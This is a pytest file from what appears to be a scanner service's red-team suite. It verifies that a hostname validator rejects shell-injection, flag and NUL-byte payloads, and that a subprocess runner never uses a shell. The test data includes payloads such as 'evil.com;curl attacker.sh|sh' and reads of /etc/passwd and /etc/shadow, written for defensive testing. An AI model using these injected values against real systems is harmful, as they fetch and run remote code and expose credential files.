"""Red-Team Vector 3: OS command injection & NUL-byte rejection pre-spawn (§5.5 / INV-07)."""

import sys
from pathlib import Path

import pytest

from scanner_worker.guardrails import (
    InvalidHostnameError,
    InvalidSubprocessArgError,
    normalize_and_validate_hostname,
    run_safe_subprocess,
)


@pytest.mark.parametrize(
    "adversarial_host",
    [
        "evil.com;curl attacker.sh|sh",
        "evil.com$(id)",
        "evil.com|cat /etc/passwd",
        "evil.com\nwhoami",
        "--config=/etc/shadow",
        "evil.com\x00.ok.com",
        "evil.com`id`",
    ],
)
def test_vector_03_domain_validator_rejects_command_injection_payloads(
    adversarial_host: str,
) -> None:
    """Shell metacharacters, flag-like tokens, newlines, and NUL bytes are rejected pre-spawn."""
    with pytest.raises(InvalidHostnameError):
        normalize_and_validate_hostname(adversarial_host)


async def test_vector_03_subprocess_runner_rejects_nul_and_never_invokes_shell(
    tmp_path: Path,
) -> None:
    """run_safe_subprocess rejects NUL bytes pre-spawn and executes with shell=False."""
    with pytest.raises(InvalidSubprocessArgError):
        await run_safe_subprocess([])

    with pytest.raises(InvalidSubprocessArgError):
        await run_safe_subprocess(["   "])

    with pytest.raises(InvalidSubprocessArgError):
        await run_safe_subprocess([sys.executable, "-c", "print('x')\x00"])

    marker_file = tmp_path / "should_never_exist"
    injection_arg = f"evil.com; touch {marker_file}"
    result = await run_safe_subprocess(
        [sys.executable, "-c", "import sys; print(sys.argv[1])", injection_arg],
        timeout_seconds=5.0,
    )

    assert result.returncode == 0
    assert result.stdout.decode("utf-8").strip() == injection_arg
    assert not marker_file.exists()
